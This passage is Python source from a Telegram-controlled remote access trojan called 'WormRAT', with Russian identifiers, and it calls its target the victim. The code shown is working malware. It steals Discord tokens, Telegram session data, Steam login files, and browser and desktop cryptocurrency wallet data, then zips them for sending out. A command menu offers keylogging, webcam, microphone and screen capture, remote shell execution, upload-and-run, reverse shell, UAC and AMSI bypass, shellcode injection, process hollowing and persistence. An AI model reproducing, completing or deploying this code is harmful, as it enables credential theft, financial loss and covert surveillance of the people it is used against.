                    con.close()
                except Exception:
                    pass
                finally:
                    try:
                        os.remove(tmp)
                    except Exception:
                        pass

        if any(данные.values()):
            результат[профиль] = данные
    return результат

def стиллер_discord():
    результат = []
    пути = [
        os.path.expandvars(r"%APPDATA%\discord\Local Storage\leveldb"),
        os.path.expandvars(r"%APPDATA%\discordcanary\Local Storage\leveldb"),
        os.path.expandvars(r"%APPDATA%\discordptb\Local Storage\leveldb"),
        os.path.expandvars(r"%APPDATA%\Lightcord\Local Storage\leveldb"),
    ]
    шаблон = re.compile(r"[A-Za-z0-9_-]{24}\.[A-Za-z0-9_-]{6}\.[A-Za-z0-9_-]{27,}")
    for путь in пути:
        if not os.path.isdir(путь):
            continue
        for файл in os.listdir(путь):
            if not файл.endswith((".log", ".ldb")):
                continue
            try:
                with open(os.path.join(путь, файл), "rb") as f:
                    данные = f.read().decode("utf-8", "ignore")
                for m in шаблон.finditer(данные):
                    токен = m.group(0)
                    if 50 < len(токен) < 120 and токен not in результат:
                        результат.append(токен)
            except Exception:
                pass
    return результат

def стиллер_telegram():
    путь = os.path.expandvars(r"%APPDATA%\Telegram Desktop\tdata")
    if not os.path.isdir(путь):
        return []
    файлы = []
    for корень, _, имена in os.walk(путь):
        for имя in имена:
            if имя.endswith((".dat", ".key")) or "map" in имя.lower():
                файлы.append(os.path.join(корень, имя))
    return файлы

def стиллер_steam():
    результат = {}
    путь = os.path.expandvars(r"%PROGRAMFILES(X86)%\Steam")
    if not os.path.isdir(путь):
        путь = os.path.expandvars(r"%PROGRAMFILES%\Steam")
    if not os.path.isdir(путь):
        return результат
    for имя in ("config\\config.vdf", "config\\loginusers.vdf"):
        полный = os.path.join(путь, имя)
        if os.path.exists(полный):
            try:
                with open(полный, "r", encoding="utf-8", errors="ignore") as f:
                    результат[имя] = f.read()[:8000]
            except Exception:
                pass
    ssfn = []
    for корень, _, имена in os.walk(путь):
        for имя in имена:
            if имя.startswith("ssfn"):
                ssfn.append(os.path.join(корень, имя))
    if ssfn:
        результат["ssfn"] = ssfn
    return результат

def стиллер_кошельки():
    результат = {}
    расширения = {
        "MetaMask": "nkbihfbeogaeaoehlefnkodbefgpgknn",
        "Trust Wallet": "egjidjbpglichdcondbcbdnbeeppgdph",
        "Phantom": "bfnaelmomeimhlpmgjnjophhpkkoljpa",
        "Ronin": "fnjhmkhhmkbjbbgafnbhbpbejedgjdnb",
        "Coinbase": "hnfanknocfeofbddgcijnmhnfnkdnaad",
    }
    браузерные_базы = {
        "Chrome": r"%LOCALAPPDATA%\Google\Chrome\User Data",
        "Edge": r"%LOCALAPPDATA%\Microsoft\Edge\User Data",
        "Brave": r"%LOCALAPPDATA%\BraveSoftware\Brave-Browser\User Data",
        "Vivaldi": r"%LOCALAPPDATA%\Vivaldi\User Data",
        "Yandex": r"%LOCALAPPDATA%\Yandex\YandexBrowser\User Data",
    }
    for имя_браузера, шаблон в браузерные_базы.items():
        база = os.path.expandvars(шаблон)
        if not os.path.isdir(база):
            continue
        for профиль in ПРОФИЛИ:
            for имя_расширения, id_расширения in расширения.items():
                путь = os.path.join(база, профиль, "Local Extension Settings", id_расширения)
                if os.path.isdir(путь):
                    файлы = []
                    for корень, _, имена in os.walk(путь):
                        for имя_ф in имена:
                            полный = os.path.join(корень, имя_ф)
                            try:
                                размер = os.path.getsize(полный)
                                if размер < 5 * 1024 * 1024:
                                    файлы.append({"путь": полный, "размер": размер})
                            except Exception:
                                pass
                    if файлы:
                        ключ = f"{имя_браузера}/{имя_расширения}"
                        результат.setdefault(ключ, []).extend(файлы)
    # Десктопные кошельки
    for имя, шаблон in {
        "Exodus": r"%APPDATA%\Exodus",
        "Electrum": r"%APPDATA%\Electrum\wallets",
        "Atomic": r"%APPDATA%\Atomic\Local Storage\leveldb",
        "Binance": r"%APPDATA%\Binance",
        "Coinomi": r"%APPDATA%\Coinomi",
    }.items():
        путь = os.path.expandvars(шаблон)
        if os.path.isdir(путь):
            файлы = []
            for корень, _, имена in os.walk(путь):
                for имя_ф in имена:
                    полный = os.path.join(корень, имя_ф)
                    try:
                        if os.path.getsize(полный) < 5 * 1024 * 1024:
                            файлы.append({"путь": полный, "размер": os.path.getsize(полный)})
                    except Exception:
                        pass
            if файлы:
                результат[имя] = файлы
    return результат

_СЕССИИ_КЭШ = None

def стиллер_сессии():
    global _СЕССИИ_КЭШ
    if _СЕССИИ_КЭШ is not None:
        return _СЕССИИ_КЭШ
    buf = io.BytesIO()
    собранные = []
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zf:
        tg = os.path.expandvars(r"%APPDATA%\Telegram Desktop\tdata")
        if os.path.isdir(tg):
            for корень, _, имена in os.walk(tg):
                for имя in имена:
                    полный = os.path.join(корень, имя)
                    try:
                        zf.write(полный, os.path.relpath(полный, os.path.dirname(tg)))
                        собранные.append(f"tg/{имя}")
                    except Exception:
                        pass
        for имя, путь in [
            ("discord", os.path.expandvars(r"%APPDATA%\discord\Local Storage")),
            ("discordcanary", os.path.expandvars(r"%APPDATA%\discordcanary\Local Storage")),
        ]:
            if os.path.isdir(путь):
                for корень, _, имена in os.walk(путь):
                    for имя_ф in имена:
                        полный = os.path.join(корень, имя_ф)
                        try:
                            zf.write(полный, f"{имя}/{os.path.relpath(полный, путь)}")
                            собранные.append(f"{имя}/{имя_ф}")
                        except Exception:
                            pass
    _СЕССИИ_КЭШ = buf.getvalue() if собранные else None
    return _СЕССИИ_КЭШ

def собрать_все_данные():
    результат = {
        "браузеры": {},
        "firefox": {},
        "discord_токены": [],
        "telegram_файлы": [],
        "steam": {},
        "кошельки": {},
    }
    try:
        результат["браузеры"] = стиллер_браузеры()
    except Exception as e:
        результат["браузеры_ошибка"] = str(e)
    try:
        результат["firefox"] = _стиллер_firefox()
    except Exception as e:
        результат["firefox_ошибка"] = str(e)
    try:
        результат["discord_токены"] = стиллер_discord()
    except Exception as e:
        результат["discord_ошибка"] = str(e)
    try:
        результат["telegram_файлы"] = стиллер_telegram() or []
    except Exception as e:
        результат["telegram_ошибка"] = str(e)
    try:
        результат["steam"] = стиллер_steam()
    except Exception as e:
        результат["steam_ошибка"] = str(e)
    try:
        результат["кошельки"] = стиллер_кошельки()
    except Exception as e:
        результат["кошельки_ошибка"] = str(e)
    return результат

def упаковать_в_zip(данные):
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zf:
        zf.writestr(
            "данные.json",
            json.dumps(данные, indent=2, ensure_ascii=False).encode("utf-8")
        )
        сессии = стиллер_сессии()
        if сессии:
            buf2 = io.BytesIO(сессии)
            with zipfile.ZipFile(buf2, "r") as src:
                for имя in src.namelist():
                    try:
                        zf.writestr(f"сессии/{имя}", src.read(имя))
                    except Exception:
                        pass
    buf.seek(0)
    return buf.getvalue()

# ============================================================
# ОБРАБОТКА ТЕКСТА
# ============================================================
def обработать_текст(текст):
    т = текст.strip()

    # --- главное меню ---
    if т == "📸 Скриншот":
        img = сделать_скриншот()
        tg_отправить_фото(img, "📸 Скриншот", rkb_главная()) if img else tg_отправить("❌ Не удалось", rkb_главная())
        return
    if т == "📷 Вебка":
        img = сделать_фото_с_вебки()
        tg_отправить_фото(img, "📷 Вебка", rkb_главная()) if img else tg_отправить("❌ Камера недоступна", rkb_главная())
        return
    if т == "🎤 Звук":
        tg_отправить("🎤 Выбери длительность:", rkb_звук())
        return
    if т == "💻 Инфо":
        инфо = инфо_о_пк()
        tg_отправить(f"<pre>{html.escape(json.dumps(инфо, indent=2, ensure_ascii=False))}</pre>", rkb_главная())
        return
    if т == "📁 Файлы":
        tg_отправить("📁 <b>Файлы</b>", rkb_файлы())
        return
    if т == "⌨️ Команда":
        СОСТОЯНИЕ["ожидание"] = "cmd"
        tg_отправить("⌨️ Введи CMD-команду:", rkb_главная())
        return
    if т == "🖥 CMD":
        tg_отправить("🖥 <b>CMD</b>", rkb_cmd())
        return
    if т == "🖱 Управление":
        tg_отправить("🖱 <b>Управление</b>", rkb_управление())
        return
    if т == "🔑 Кейлоггер":
        tg_отправить("🔑 <b>Кейлоггер</b>", rkb_кейлоггер())
        return
    if т == "⚙️ Система":
        tg_отправить("⚙️ <b>Система</b>", rkb_система())
        return
    if т == "🌐 Сеть":
        tg_отправить("🌐 <b>Сеть</b>", rkb_сеть())
        return
    if т == "🎛 Эффекты":
        tg_отправить("🎛 <b>Эффекты</b>", rkb_эффекты())
        return
    if т == "📋 Буфер":
        tg_отправить("📋 <b>Буфер</b>", rkb_буфер())
        return
    if т == "🕶 Стелс":
        tg_отправить("🕶 <b>Стелс</b>", rkb_стелс())
        return
    if т == "🕵 Стиллер":
        tg_отправить("🕵 <b>Стиллер</b>\nВыбери, что забрать:", rkb_стиллер())
        return
    if т == "🔄 Меню":
        tg_отправить("🐛 <b>WormRAT</b>\nВыбери раздел:", rkb_главная())
        return
    if т == "⬅️ Назад":
        tg_отправить("🐛 <b>WormRAT</b>\nВыбери раздел:", rkb_главная())
        return

    # --- стиллер: браузеры ---
    if т == "🕸 Chromium":
        данные = стиллер_браузеры()
        строки = []
        for браузер, инфо in данные.items():
            строки.append(f"=== {браузер} ===")
            строки.append(f"паролей: {len(инфо.get('пароли', []))}")
            строки.append(f"кук: {len(инфо.get('куки', []))}")
            строки.append(f"история: {len(инфо.get('история', []))}")
            строки.append(f"автозаполнение: {len(инфо.get('автозаполнение', []))}")
        tg_отправить(f"<pre>{html.escape(chr(10).join(строки)[:4000] or 'ничего не найдено')}</pre>", rkb_стиллер())
        return
    if т == "🦊 Firefox":
        данные = _стиллер_firefox()
        строки = []
        for профиль, инфо in данные.items():
            строки.append(f"=== {профиль} ===")
            строки.append(f"паролей: {len(инфо.get('пароли', []))}")
            строки.append(f"кук: {len(инфо.get('куки', []))}")
            строки.append(f"история: {len(инфо.get('история', []))}")
        tg_отправить(f"<pre>{html.escape(chr(10).join(строки)[:4000] or 'ничего не найдено')}</pre>", rkb_стиллер())
        return
    if т == "🍪 Куки":
        данные = стиллер_браузеры()
        строки = []
        for браузер, инфо in данные.items():
            for к in инфо.get("куки", []):
                строки.append(f"[{браузер}] {к['домен']} | {к['имя']}={к['значение'][:50]}")
        tg_отправить(f"<pre>{html.escape(chr(10).join(строки)[:4000] or 'кук нет')}</pre>", rkb_стиллер())
        return
    if т == "🔑 Пароли":
        данные = стиллер_браузеры()
        строки = []
        for браузер, инфо in данные.items():
            for п in инфо.get("пароли", []):
                строки.append(f"[{браузер}] {п['url']} | {п['логин']} | {п['пароль']}")
        tg_отправить(f"<pre>{html.escape(chr(10).join(строки)[:4000] or 'паролей нет')}</pre>", rkb_стиллер())
        return
    if т == "📜 История":
        данные = стиллер_браузеры()
        строки = []
        for браузер, инфо in данные.items():
            for и in инфо.get("история", [])[:100]:
                строки.append(f"[{браузер}] {и['url']}")
        tg_отправить(f"<pre>{html.escape(chr(10).join(строки)[:4000] or 'истории нет')}</pre>", rkb_стиллер())
        return
    if т == "📝 Автозаполнение":
        данные = стиллер_браузеры()
        строки = []
        for браузер, инфо in данные.items():
            for а in инфо.get("автозаполнение", [])[:100]:
                строки.append(f"[{браузер}] {а['поле']}: {а['значение'][:50]}")
        tg_отправить(f"<pre>{html.escape(chr(10).join(строки)[:4000] or 'автозаполнения нет')}</pre>", rkb_стиллер())
        return
    if т == "🎮 Discord":
        токены = стиллер_discord()
        tg_отправить(f"<pre>{html.escape(chr(10).join(токены)[:4000] or 'токенов нет')}</pre>", rkb_стиллер())
        return
    if т == "✈️ Telegram":
        файлы = стиллер_telegram()
        if файлы:
            tg_отправить(f"<pre>{html.escape(chr(10).join(файлы)[:4000])}</pre>", rkb_стиллер())
        else:
            tg_отправить("telegram tdata не найден", rkb_стиллер())
        return
    if т == "🎮 Steam":
        данные = стиллер_steam()
        tg_отправить(f"<pre>{html.escape(json.dumps(данные, ensure_ascii=False, indent=2)[:4000])}</pre>", rkb_стиллер())
        return
    if т == "💰 Кошельки":
        данные = стиллер_кошельки()
        tg_отправить(f"<pre>{html.escape(json.dumps(данные, ensure_ascii=False, indent=2)[:4000])}</pre>", rkb_стиллер())
        return
    if т == "📦 Всё в ZIP":
        tg_отправить("⏳ Собираю всё...", rkb_стиллер())
        данные = собрать_все_данные()
        архив = упаковать_в_zip(данные)
        tg_отправить_документ(архив, "стиллер.zip", "📦 Всё в ZIP", rkb_стиллер())
        return
    if т == "📥 Скачать ZIP":
        tg_отправить("⏳ Собираю ZIP...", rkb_стиллер())
        данные = собрать_все_данные()
        архив = упаковать_в_zip(данные)
        tg_отправить_документ(архив, "стиллер.zip", "📥 ZIP", rkb_стиллер())
        return

    # --- файлы ---
    if т == "📂 Список":
        СОСТОЯНИЕ["ожидание"] = "ls"
        tg_отправить("📂 Введи путь (или пусто):", rkb_файлы())
        return
    if т == "⬆️ Перейти":
        СОСТОЯНИЕ["ожидание"] = "cd"
        tg_отправить("⬆️ Введи путь:", rkb_файлы())
        return
    if т == "⬇️ Скачать":
        СОСТОЯНИЕ["ожидание"] = "download"
        tg_отправить("⬇️ Введи путь к файлу:", rkb_файлы())
        return
    if т == "⬆️ Загрузить":
        СОСТОЯНИЕ["ожидание"] = "upload_path"
        tg_отправить("⬆️ Введи путь на цели:", rkb_файлы())
        return
    if т == "📥 Загрузить + запустить":
        СОСТОЯНИЕ["ожидание"] = "upload_run"
        tg_отправить("📥 Отправь файл (документ) — сохраню в Downloads и запущу.", rkb_файлы())
        return
    if т == "🗑 Удалить":
        СОСТОЯНИЕ["ожидание"] = "rm"
        tg_отправить("🗑 Введи путь для удаления:", rkb_файлы())
        return
    if т == "📁 Создать папку":
        СОСТОЯНИЕ["ожидание"] = "mkdir"
        tg_отправить("📁 Введи путь для создания:", rkb_файлы())
        return
    if т == "🖥 Диски":
        tg_отправить(f"<pre>{html.escape(список_дисков())}</pre>", rkb_файлы())
        return
    if т == "🔍 Поиск":
        СОСТОЯНИЕ["ожидание"] = "search"
        tg_отправить("🔍 Введи маску (например .txt):", rkb_файлы())
        return

    # --- звук ---
    if т == "🎤 5 сек":
        _записать_и_отправить(5)
        return
    if т == "🎤 10 сек":
        _записать_и_отправить(10)
        return
    if т == "🎤 30 сек":
        _записать_и_отправить(30)
        return
    if т == "🎤 60 сек":
        _записать_и_отправить(60)
        return
    if т == "🎤 Своё":
        СОСТОЯНИЕ["ожидание"] = "audio_custom"
        tg_отправить("✏️ Введи длительность в секундах (1-120):", rkb_звук())
        return

    # --- cmd ---
    if т == "📋 CMD справка":
        tg_отправить(
            "🖥 <b>CMD</b>\n\n"
            "Кнопка «🖥 CMD» внизу — откроет окно cmd на жертве.\n"
            "Кнопка «⌨️ Команда» — выполнит команду и вернёт вывод.\n\n"
            "Примеры команд:\n"
            "<code>ipconfig</code>\n"
            "<code>dir C:\\</code>\n"
            "<code>tasklist</code>\n"
            "<code>whoami</code>\n"
            "<code>systeminfo</code>",
            rkb_cmd())
        return
    if т == "🖥 Открыть cmd":
        tg_отправить(открыть_cmd(), rkb_cmd())
        return

    # --- управление ---
    if т == "🖱 ЛКМ":
        tg_отправить(клик_мыши("левая"), rkb_управление())
        return
    if т == "🖱 ПКМ":
        tg_отправить(клик_правой(), rkb_управление())
        return
    if т == "🔒 Блок мыши":
        tg_отправить(блокировать_мышь(True), rkb_управление())
        return
    if т == "🔓 Разблок мыши":
        tg_отправить(блокировать_мышь(False), rkb_управление())
        return
    if т == "🔒 Блок клавы":
        tg_отправить(блокировать_клаву(True), rkb_управление())
        return
    if т == "🔓 Разблок клавы":
        tg_отправить(блокировать_клаву(False), rkb_управление())
        return
    if т == "⌨️ Ввод текста":
        СОСТОЯНИЕ["ожидание"] = "kb_type"
        tg_отправить("⌨️ Введи текст для печати:", rkb_управление())
        return
    if т == "🖱 Движение":
        СОСТОЯНИЕ["ожидание"] = "mouse_move"
        tg_отправить("🖱 Введи x,y (например 500,300):", rkb_управление())
        return

    # --- кейлоггер ---
    if т == "▶️ Кейлоггер старт":
        tg_отправить(кейлог_старт(), rkb_кейлоггер())
        return
    if т == "⏹ Кейлоггер стоп":
        buf = кейлог_стоп()
        tg_отправить(
            f"🔑 Кейлоггер:\n<pre>{html.escape(buf[-4000:]) or '(пусто)'}</pre>",
            rkb_кейлоггер())
        return
    if т == "💾 Кейлоггер в файл":
        tg_отправить(кейлог_в_файл(), rkb_кейлоггер())
        return

    # --- система ---
    if т == "🔒 Блок экрана":
        tg_отправить(заблокировать_экран(), rkb_система())
        return
    if т == "🔄 Перезагрузка":
        tg_отправить(перезагрузить_пк(), rkb_система())
        return
    if т == "⏻ Выключение":
        tg_отправить(выключить_пк(), rkb_система())
        return
    if т == "❌ Отмена выключения":
        tg_отправить(отменить_выключение(), rkb_система())
        return
    if т == "🛏 Сон":
        tg_отправить(сон(), rkb_система())
        return
    if т == "🖥 Выкл. монитор":
        tg_отправить(выключить_монитор(), rkb_система())
        return
    if т == "💿 Открыть CD":
        tg_отправить(открыть_cd(), rkb_система())
        return
    if т == "💀 BSOD":
        tg_отправить(bsod(), rkb_система())
        return
    if т == "📌 Автозапуск x3":
        tg_отправить(автозапуск(), rkb_система())
        return
    if т == "📌 Убрать автозапуск":
        tg_отправить(убрать_автозапуск(), rkb_система())
        return
    if т == "📋 Список автозагрузки":
        tg_отправить(f"<pre>{html.escape(список_автозагрузки())}</pre>", rkb_система())
        return
    if т == "🗑 Самоудаление":
        самоудаление()
        return
    if т == "🧩 Процессы":
        tg_отправить(f"<pre>{html.escape(процессы())}</pre>", rkb_система())
        return
    if т == "🧩 Службы":
        tg_отправить(f"<pre>{html.escape(службы())}</pre>", rkb_система())
        return
    if т == "📝 Реестр чтение":
        СОСТОЯНИЕ["ожидание"] = "registry_read"
        tg_отправить("📝 Введи путь (HKLM\\... или HKCU\\...):", rkb_система())
        return
    if т == "📝 Реестр запись":
        СОСТОЯНИЕ["ожидание"] = "registry_write"
        tg_отправить("📝 Введи: путь|имя|значение (через |):", rkb_система())
        return
    if т == "📝 Реестр удалить":
        СОСТОЯНИЕ["ожидание"] = "registry_delete"
        tg_отправить("📝 Введи: путь|имя (через |):", rkb_система())
        return
    if т == "🔋 Батарея":
        tg_отправить(батарея(), rkb_система())
        return
    if т == "⚙ Драйверы":
        tg_отправить(f"<pre>{html.escape(драйверы())}</pre>", rkb_система())
        return
    if т == "⏱ Аптайм":
        tg_отправить(аптайм(), rkb_система())
        return
    if т == "🖥 RDP вкл":
        tg_отправить(rdp_вкл(), rkb_система())
        return
    if т == "🖥 RDP выкл":
        tg_отправить(rdp_выкл(), rkb_система())
        return
    if т == "❌ Убить процесс":
        СОСТОЯНИЕ["ожидание"] = "process_kill"
        tg_отправить("❌ Введи имя процесса (например notepad.exe):", rkb_система())
        return
    if т == "▶️ Запустить процесс":
        СОСТОЯНИЕ["ожидание"] = "process_start"
        tg_отправить("▶️ Введи путь к exe:", rkb_система())
        return
    if т == "▶️ Старт службы":
        СОСТОЯНИЕ["ожидание"] = "service_start"
        tg_отправить("▶️ Введи имя службы:", rkb_система())
        return
    if т == "⏹ Стоп службы":
        СОСТОЯНИЕ["ожидание"] = "service_stop"
        tg_отправить("⏹ Введи имя службы:", rkb_система())
        return

    # --- сеть ---
    if т == "Соединения":
        tg_отправить(f"<pre>{html.escape(netstat())}</pre>", rkb_сеть())
        return
    if т == "Wi-Fi все":
        tg_отправить(f"<pre>{html.escape(wifi_профили())}</pre>", rkb_сеть())
        return
    if т == "Wi-Fi текущий":
        tg_отправить(f"<pre>{html.escape(wifi_текущий())}</pre>", rkb_сеть())
        return
    if т == "IP-конфиг":
        tg_отправить(f"<pre>{html.escape(ipconfig())}</pre>", rkb_сеть())
        return
    if т == "Браузеры":
        tg_отправить(f"<pre>{html.escape(json.dumps(стиллер_браузеры(), ensure_ascii=False)[:4000])}</pre>", rkb_сеть())
        return
    if т == "Программы":
        tg_отправить(f"<pre>{html.escape(установленные_программы())}</pre>", rkb_сеть())
        return
    if т == "👥 Пользователи":
        tg_отправить(f"<pre>{html.escape(пользователи())}</pre>", rkb_сеть())
        return
    if т == "🔌 Порты":
        tg_отправить(f"<pre>{html.escape(порты())}</pre>", rkb_сеть())
        return
    if т == "📡 Ping":
        СОСТОЯНИЕ["ожидание"] = "ping"
        tg_отправить("📡 Введи хост:", rkb_сеть())
        return
    if т == "🔍 DNS":
        СОСТОЯНИЕ["ожидание"] = "dns"
        tg_отправить("🔍 Введи хост:", rkb_сеть())
        return
    if т == "🧭 Traceroute":
        СОСТОЯНИЕ["ожидание"] = "traceroute"
        tg_отправить("🧭 Введи хост:", rkb_сеть())
        return
    if т == "🔗 Reverse shell":
        СОСТОЯНИЕ["ожидание"] = "reverse_shell"
        tg_отправить("🔗 Введи хост:порт (например 1.2.3.4:4444):", rkb_сеть())
        return
    if т == "🧦 SOCKS":
        СОСТОЯНИЕ["ожидание"] = "socks"
        tg_отправить("🧦 Введи порт (например 1080):", rkb_сеть())
        return
    if т == "🔀 Port forward":
        СОСТОЯНИЕ["ожидание"] = "port_forward"
        tg_отправить("🔀 Введи локальный_порт|хост:порт (например 8080|127.0.0.1:80):", rkb_сеть())
        return
    if т == "🧅 Tor":
        tg_отправить(tor_start(), rkb_сеть())
        return
    if т == "🧦 Стоп SOCKS":
        tg_отправить(socks_stop(), rkb_сеть())
        return
    if т == "🔀 Стоп forward":
        tg_отправить(port_forward_stop(), rkb_сеть())
        return

    # --- эффекты ---
    if т == "💬 Окно-сообщение":
        СОСТОЯНИЕ["ожидание"] = "msg"
        tg_отправить("💬 Введи текст сообщения:", rkb_эффекты())
        return
    if т == "🔊 Писк":
        tg_отправить(писк(), rkb_эффекты())
        return
    if т == "🖼 Обои":
        СОСТОЯНИЕ["ожидание"] = "wallpaper"
        tg_отправить("🖼 Введи путь к картинке:", rkb_эффекты())
        return
    if т == "🌐 Открыть URL":
        СОСТОЯНИЕ["ожидание"] = "open_url"
        tg_отправить("🌐 Введи URL:", rkb_эффекты())
        return
    if т == "🔊 Громкость":
        СОСТОЯНИЕ["ожидание"] = "volume"
        tg_отправить("🔊 Введи уровень 0-100 (или пусто — показать):", rkb_эффекты())
        return
    if т == "🔆 Яркость":
        СОСТОЯНИЕ["ожидание"] = "brightness"
        tg_отправить("🔆 Введи уровень 0-100 (или пусто — показать):", rkb_эффекты())
        return
    if т == "🗣 Голос":
        СОСТОЯНИЕ["ожидание"] = "speak"
        tg_отправить("🗣 Введи текст для озвучки:", rkb_эффекты())
        return
    if т == "🎵 Музыка":
        СОСТОЯНИЕ["ожидание"] = "play_audio"
        tg_отправить("🎵 Отправь аудиофайл (документом) — wav/mp3/ogg.", rkb_эффекты())
        return
    if т == "⏹ Стоп аудио":
        tg_отправить(остановить_аудио(), rkb_эффекты())
        return

    # --- буфер ---
    if т == "📥 Буфер получить":
        tg_отправить(f"📋 Буфер:\n<pre>{html.escape(получить_буфер())}</pre>", rkb_буфер())
        return
    if т == "📤 Буфер установить":
        СОСТОЯНИЕ["ожидание"] = "clipboard_set"
        tg_отправить("📤 Введи текст для буфера:", rkb_буфер())
        return
    if т == "🧹 Буфер очистить":
        tg_отправить(очистить_буфер(), rkb_буфер())
        return
    if т == "👁 Буфер монитор":
        tg_отправить(clipboard_monitor_start(), rkb_буфер())
        return

    # --- стелс ---
    if т == "🔍 Anti-VM":
        tg_отправить(anti_vm(), rkb_стелс())
        return
    if т == "🔍 Anti-Debug":
        tg_отправить(anti_debug(), rkb_стелс())
        return
    if т == "🔍 Anti-Sandbox":
        tg_отправить(anti_sandbox(), rkb_стелс())
        return
    if т == "🎭 Маскировка":
        tg_отправить(masquerade(), rkb_стелс())
        return
    if т == "⬆️ UAC bypass":
        tg_отправить(uac_bypass(), rkb_стелс())
        return
    if т == "👑 Privilege escalation":
        tg_отправить(priv_esc(), rkb_стелс())
        return
    if т == "🔑 Token steal":
        СОСТОЯНИЕ["ожидание"] = "steal_token"
        tg_отправить("🔑 Введи pid:", rkb_стелс())
        return
    if т == "🛡 AMSI bypass":
        tg_отправить(amsi_bypass(), rkb_стелс())
        return
    if т == "🛡 ETW patch":
        tg_отправить(etw_patch(), rkb_стелс())
        return
    if т == "🧬 Unhook ntdll":
        tg_отправить(unhook_ntdll(), rkb_стелс())
        return
    if т == "💉 Inject DLL":
        СОСТОЯНИЕ["ожидание"] = "inject_dll"
        tg_отправить("💉 Введи pid|путь_к_dll:", rkb_стелс())
        return
    if т == "💉 Inject shellcode":
        СОСТОЯНИЕ["ожидание"] = "inject_shellcode"
        tg_отправить("💉 Введи pid|shellcode_hex:", rkb_стелс())
        return
    if т == "🕳 Hollow process":
        СОСТОЯНИЕ["ожидание"] = "hollow_process"
        tg_отправить("🕳 Введи target_exe|payload_exe:", rkb_стелс())
        return
    if т == "🔑 Steal token":
        СОСТОЯНИЕ["ожидание"] = "steal_token"
        tg_отправить("🔑 Введи pid:", rkb_стелс())
        return
    if т == "🙈 Hide thread":
        tg_отправить(hide_thread(), rkb_стелс())
        return
    if т == "🐕 Watchdog":
        tg_отправить(watchdog_start(), rkb_стелс())
        return
    if т == "⏹ Стоп watchdog":
        tg_отправить(watchdog_stop(), rkb_стелс())
        return

    # --- ожидание ввода ---
    ожидание = СОСТОЯНИЕ.get("ожидание")
    СОСТОЯНИЕ["ожидание"] = None

    if ожидание == "cmd":
        tg_отправить(f"<pre>{html.escape(выполнить_cmd(текст))}</pre>", rkb_главная())
        return
    if ожидание == "ls":
        tg_отправить(f"<pre>{html.escape(список_файлов(текст))}</pre>", rkb_файлы())
        return
    if ожидание == "cd":
        tg_отправить(f"<pre>{html.escape(перейти_в_папку(текст))}</pre>", rkb_файлы())
        return
    if ожидание == "rm":
        tg_отправить(удалить_файл(текст), rkb_файлы())
        return
    if ожидание == "mkdir":
        tg_отправить(создать_папку(текст), rkb_файлы())
        return
    if ожидание == "search":
        tg_отправить(f"<pre>{html.escape(поиск_файлов(текст))}</pre>", rkb_файлы())
        return
    if ожидание == "download":
        данные = скачать_файл(текст)
        if данные:
            tg_отправить_документ(данные, os.path.basename(текст), f"⬇️ {html.escape(текст)}", rkb_файлы())
        else:
            tg_отправить(f"❌ Не смог скачать {html.escape(текст)}", rkb_файлы())
        return
    if ожидание == "upload_path":
        СОСТОЯНИЕ["путь_загрузки"] = текст
        СОСТОЯНИЕ["ожидание"] = "upload_file"
        tg_отправить("⬆️ Теперь отправь файл (документ):", rkb_файлы())
        return
    if ожидание == "upload_file":
        СОСТОЯНИЕ["ожидание"] = None
        СОСТОЯНИЕ["путь_загрузки"] = None
        tg_отправить("❌ Отменено. Жду файл только через «⬆️ Загрузить».", rkb_файлы())
        return
    if ожидание == "upload_run":
        СОСТОЯНИЕ["ожидание"] = "upload_run"
        tg_отправить("📥 Жду файл (документ), не текст.", rkb_файлы())
        return
    if ожидание == "play_audio":
        СОСТОЯНИЕ["ожидание"] = "play_audio"
        tg_отправить("🎵 Жду аудиофайл (документ), не текст.", rkb_эффекты())
        return
    if ожидание == "kb_type":
        tg_отправить(ввести_текст(текст), rkb_управление())
        return
    if ожидание == "mouse_move":
        try:
            x, y = текст.split(",")
            tg_отправить(двигать_мышь(x.strip(), y.strip()), rkb_управление())
        except Exception:
            tg_отправить("❌ Формат: x,y", rkb_управление())
        return
    if ожидание == "msg":
        tg_отправить(показать_окно(текст), rkb_эффекты())
        return
    if ожидание == "wallpaper":
        tg_отправить(сменить_обои(текст), rkb_эффекты())
        return
    if ожидание == "open_url":
        tg_отправить(открыть_url(текст), rkb_эффекты())
        return
    if ожидание == "volume":
        tg_отправить(громкость(текст if текст.strip() else None), rkb_эффекты())
        return
    if ожидание == "brightness":
        tg_отправить(яркость(текст if текст.strip() else None), rkb_эффекты())
        return
    if ожидание == "speak":
        tg_отправить(сказать(текст), rkb_эффекты())
        return
    if ожидание == "audio_custom":
        try:
            сек = int(текст.strip())
            if 1 <= сек <= 120:
                _записать_и_отправить(сек)
            else:
                tg_отправить("❌ 1-120", rkb_звук())
        except Exception:
            tg_отправить("❌ Число", rkb_звук())
        return
    if ожидание == "clipboard_set":
        tg_отправить(установить_буфер(текст), rkb_буфер())
        return
    if ожидание == "registry_read":
        tg_отправить(f"<pre>{html.escape(реестр_чтение(текст))}</pre>", rkb_система())
        return
    if ожидание == "registry_write":
        части = текст.split("|")
        if len(части) < 3:
            tg_отправить("❌ Формат: путь|имя|значение", rkb_система())
            return
        tg_отправить(реестр_запись(части[0].strip(), части[1].strip(), части[2].strip()), rkb_система())
        return
    if ожидание == "registry_delete":
        части = текст.split("|")
        if len(части) < 2:
            tg_отправить("❌ Формат: путь|имя", rkb_система())
            return
        tg_отправить(реестр_удаление(части[0].strip(), части[1].strip()), rkb_система())
        return
    if ожидание == "process_kill":
        tg_отправить(убить_процесс(текст), rkb_система())
        return
    if ожидание == "process_start":
        tg_отправить(запустить_процесс(текст), rkb_система())
        return
    if ожидание == "service_start":
        tg_отправить(служба_старт(текст), rkb_система())
        return
    if ожидание == "service_stop":
        tg_отправить(служба_стоп(текст), rkb_система())
        return
    if ожидание == "ping":
        tg_отправить(f"<pre>{html.escape(пинг(текст))}</pre>", rkb_сеть())
        return
    if ожидание == "dns":
        tg_отправить(f"<pre>{html.escape(dns_lookup(текст))}</pre>", rkb_сеть())
        return
    if ожидание == "traceroute":
        tg_отправить(f"<pre>{html.escape(traceroute(текст))}</pre>", rkb_сеть())
        return
    if ожидание == "reverse_shell":
        try:
            хост, порт = текст.rsplit(":", 1)
            tg_отправить(reverse_shell(хост.strip(), int(порт.strip())), rkb_сеть())
        except Exception:
            tg_отправить("❌ Формат: хост:порт", rkb_сеть())
        return
    if ожидание == "socks":
        try:
            tg_отправить(socks_start(int(текст.strip())), rkb_сеть())
        except Exception:
            tg_отправить("❌ Введи порт числом", rkb_сеть())
        return
